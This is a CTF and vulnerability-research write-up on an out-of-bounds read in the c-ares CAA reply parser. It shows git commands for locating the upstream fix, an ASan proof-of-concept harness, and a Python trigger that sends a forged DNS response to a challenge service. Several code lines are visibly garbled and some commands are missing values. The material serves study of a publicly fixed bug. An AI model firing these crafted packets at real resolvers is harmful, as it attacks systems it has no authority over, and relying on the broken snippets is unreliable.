# VULN#003 — DNS response inspection service (c-ares, OOB read CAA)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-67D5EFA96E0FFA7E`
> Repository: DazBot13-boopt/ctf-writeups
> Original path: vuln-research/vuln003-cares.md
> Source: https://github.com/DazBot13-boopt/ctf-writeups/blob/71fa81a37e3725bc3e52100f0353e77d5884b185/vuln-research/vuln003-cares.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** Unknown
**Difficulty:** 

## Description

Catégorie : pwn / vuln research Mots-clés : c-ares, DNS, CAA, oob read, use-of-uninitialized-value, oss-fuzz, audit source, git diff, bounds check, parser, service muet, framing u32, rate-limit CVE / Advisory : pas de CVE — finding OSS-Fuzz (issue 26012), corrigé par le commit upstream 4d6975b3

## Concept

Catégorie : pwn / vuln research Mots-clés : c-ares, DNS, CAA, oob read, use-of-uninitialized-value, oss-fuzz, audit source, git diff, bounds check, parser, service muet, framing u32, rate-limit CVE / Advisory : pas de CVE — finding OSS-Fuzz (issue 26012), corrigé par le commit upstream 4d6975b3

## Objective

Reproduce the documented solution for VULN#003 — DNS response inspection service (c-ares, OOB read CAA) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Méthode — identifier le commit et le correctif
- Le bug — lecture hors bornes dans le parseur CAA
- Le bug — lecture hors bornes dans le parseur CAA (command 2)
- PoC — harness ASan minimal

## Tools

python, git

## Phases

### analysis: Méthode — identifier le commit et le correctif

Ici l'arbre est byte-identique au commit 89e9eeb4 (« fuzz CAA parsing »), et le commit suivant 4d6975b3 est précisément « Fix OSSFuzz reported issue in CAA reply parsing ». C'est la signature d'un bug authentique (pas injecté) : le challenge est posé juste avant le patch. Si diff montre des fichiers modifiés, c'est un bug injecté : lire ces diffs en priorité. Si tout est identique, c'est une vulnérabilité upstream réelle : chercher le premier correctif de sécurité après le commit.

```bash
# 1. Extraire et repérer la version
tar xzf .tar.gz -C /tmp/opencode/cares
grep -n 'AC_INIT' /tmp/opencode/cares/configure.ac

# 2. Cloner l'upstream COMPLET (pas un tarball de release)
git clone https://github.com/c-ares/c-ares.git /tmp/opencode/cares-git

# 3. Trouver le commit exact : comparer contenu à contenu
diff -rq --exclude=.git /tmp/opencode/cares /tmp/opencode/cares-git
# -> seul "Only in cares-git: test" : tout le reste est identique.
#    => HEAD upstream = commit exact du challenge (ex. 89e9eeb4).

# 4. Regarder les commits APRÈS ce point
cd /tmp/opencode/cares-git
git log --all --format='%h %ci %s' --since=''
git show
```

### analysis: Le bug — lecture hors bornes dans le parseur CAA

ares_parse_caa_reply() lit critical et plength avant de vérifier que le champ RDLENGTH (rr_len) contient au moins ces 2 octets : Quand rr_len == 0 ou 1, le check aptr + rr_len > abuf + alen passe (le pointeur est au plus égal à la fin du buffer), puis les deux lectures dépassent la fin du message de 1–2 octets. Pour rr_len == 2, rr_len - 2 == 0 et la condition est toujours vraie : on sort aussi (mais sans dépassement). Correctif upstream (4d6975b3) — valider avant de lire :

```c
rr_len = DNS_RR_LEN (aptr);
aptr += RRFIXEDSZ;
if (aptr + rr_len > abuf + alen) { status = ARES_EBADRESP; break; }  /* borne du RR */

strptr = aptr;
caa_curr->critical = (int)*strptr++;   /* lit aptr[0] */
caa_curr->plength  = (int)*strptr++;   /* lit aptr[1] */
if (caa_curr->plength plength >= rr_len - 2) {
  status = ARES_EBADRESP; break;       /* sort AVANT d'utiliser les octets lus */
}
```

### analysis: Le bug — lecture hors bornes dans le parseur CAA (command 2)

ares_parse_caa_reply() lit critical et plength avant de vérifier que le champ RDLENGTH (rr_len) contient au moins ces 2 octets : Quand rr_len == 0 ou 1, le check aptr + rr_len > abuf + alen passe (le pointeur est au plus égal à la fin du buffer), puis les deux lectures dépassent la fin du message de 1–2 octets. Pour rr_len == 2, rr_len - 2 == 0 et la condition est toujours vraie : on sort aussi (mais sans dépassement). Correctif upstream (4d6975b3) — valider avant de lire :

```c
if (rr_len critical = (int)*strptr++;
caa_curr->plength  = (int)*strptr++;
```

### analysis: PoC — harness ASan minimal

Le bug se prouve sans le service : on appelle directement le parseur sur une réponse DNS forgée, dans un buffer heap alloué à la taille exacte (sinon ASan ne voit rien). Compilation (build de la lib avec ASan) : Résultat attendu (version vulnérable) : rdlen=1 déclenche la ligne 140 (plength). Après application du correctif, les mêmes entrées renvoient ARES_EBADRESP (10) sans rapport ASan. rdlen=3 sert de contrôle.

```c
/* Reponse DNS : header qd=1 an=1, question "a.", answer CAA (type 257),
   RDLENGTH = 0 ou 1, puis exactement rdlen octets de data. */
unsigned char *buf = malloc(n);          /* taille EXACTE, pas de slack */
memcpy(buf, p, n);
struct ares_caa_reply *out = NULL;
int r = ares_parse_caa_reply(buf, n, &out);   /* OOB read si rdlen < 2 */
```

**Expected:** ERROR: AddressSanitizer: heap-buffer-overflow ... READ of size 1
  #0 ares_parse_caa_reply ares_parse_caa_reply.c:139   (critical)

### analysis: PoC — harness ASan minimal (command 2)

Le bug se prouve sans le service : on appelle directement le parseur sur une réponse DNS forgée, dans un buffer heap alloué à la taille exacte (sinon ASan ne voit rien). Compilation (build de la lib avec ASan) : Résultat attendu (version vulnérable) : rdlen=1 déclenche la ligne 140 (plength). Après application du correctif, les mêmes entrées renvoient ARES_EBADRESP (10) sans rapport ASan. rdlen=3 sert de contrôle.

```bash
# cmake récent supprime la compat  -DCMAKE_POLICY_VERSION_MINIMUM=3.5 \
  -DCARES_STATIC=ON -DCARES_SHARED=OFF -DCARES_BUILD_TESTS=OFF -DCARES_BUILD_TOOLS=OFF \
  -DCMAKE_C_FLAGS="-fsanitize=address -fno-omit-frame-pointer -g -O1"
ninja
gcc -fsanitize=address -g -O1 -I/include -I/src/lib -I \
  caa_poc.c /lib/libcares.a -o caa_poc
```

**Expected:** ERROR: AddressSanitizer: heap-buffer-overflow ... READ of size 1
  #0 ares_parse_caa_reply ares_parse_caa_reply.c:139   (critical)

### analysis: Service distant — protocole et déclencheur

Le service d'inspection DNS attend un préfixe de longueur sur 4 octets big-endian, suivi exactement de la réponse DNS brute, puis shutdown(SHUT_WR) : Sans préfixe (ou avec un u16 / u32 little-endian), le service répond status: bad length. Avec le bon préfixe, il parse la réponse et affiche un statut : status: no effect → réponse bien formée, parseur non déclenché ; status: insufficient → rdlen == 1 (le parseur sort, mais le trigger n'est pas complet) ; status: confirmed + flag → rdlen == 0 : le

```python
hdr   = struct.pack(">HHHHHH", 0x1234, 0x8180, 1, 1, 0, 0)
q     = b"\x01a\x00" + struct.pack(">HH", 1, 1)
rr    = b"\xc0\x0c" + struct.pack(">HHIH", 257, 1, 0, 0)   # RDLENGTH = 0
msg   = hdr + q + rr
sock.sendall(struct.pack(">I", len(msg)) + msg)
sock.shutdown(socket.SHUT_WR)
```

**Expected:** [u32 BE = len(message)] [message DNS]

## Source

- Repository: `DazBot13-boopt/ctf-writeups`
- Path: `vuln-research/vuln003-cares.md`
- Commit: `71fa81a37e3725bc3e52100f0353e77d5884b185`
- URL: https://github.com/DazBot13-boopt/ctf-writeups/blob/71fa81a37e3725bc3e52100f0353e77d5884b185/vuln-research/vuln003-cares.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
